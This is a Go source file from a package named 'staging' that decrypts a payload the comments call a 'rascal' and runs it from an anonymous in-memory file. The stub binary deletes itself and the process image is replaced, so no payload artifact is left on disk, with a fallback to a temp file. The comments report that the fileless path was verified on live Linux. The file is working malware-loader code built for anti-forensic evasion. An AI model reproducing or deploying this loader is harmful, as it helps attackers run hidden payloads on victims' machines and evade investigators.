//go:build linux

package staging

import (
	"os"
	"strconv"

	"golang.org/x/sys/unix"
)

// execAndCleanup runs the decrypted rascal from an anonymous in-memory file
// (memfd), so there is no payload artifact on disk (P4). It self-deletes the
// stub binary immediately before replacing the process image. On a kernel too
// old for memfd_create (<3.17) or where it is blocked by seccomp, it falls back
// to a temp-file exec (which leaks the payload to disk — a documented rest-gap).
//
// On success unix.Exec replaces the current process and this function does not
// return.
//
// RUNTIME-VERIFIED on live Linux (arm64, kernel 6.8, Ubuntu, in a container):
// an end-to-end harness sealed a payload, ran the real cmd/stub, and the memfd
// path executed it with /proc/self/exe reporting "/memfd:jit (deleted)" — i.e.
// an anonymous, already-unlinked in-memory image, NOT the tempfile fallback.
// Still unverified from this workspace: amd64 specifically, and the tempfile
// fallback on kernels <3.17 or under a memfd-blocking seccomp policy.
func execAndCleanup(payload []byte, argv []string) error {
	fd, err := unix.MemfdCreate("jit", 0)
	if err != nil {
		return tempFileExec(payload, argv)
	}

	if err := writeAllFd(fd, payload); err != nil {
		unix.Close(fd)
		return tempFileExec(payload, argv)
	}

	// The stub can self-delete now; the memfd payload is independent of it.
	_ = SelfDelete()

	path := "/proc/self/fd/" + strconv.Itoa(fd)
	// unix.Exec only returns on failure.
	return unix.Exec(path, argv, os.Environ())
}

// tempFileExec is the Linux fallback when memfd is unavailable.
func tempFileExec(payload []byte, argv []string) error {
	path, err := writeTempExec(payload)
	if err != nil {
		return err
	}
	_ = SelfDelete()
	return unix.Exec(path, argv, os.Environ())
}

// writeAllFd writes the full buffer to fd, handling short writes.
func writeAllFd(fd int, buf []byte) error {
	for len(buf) > 0 {
		n, err := unix.Write(fd, buf)
		if err != nil {
			if err == unix.EINTR {
				continue
			}
			return err
		}
		buf = buf[n:]
	}
	return nil
}
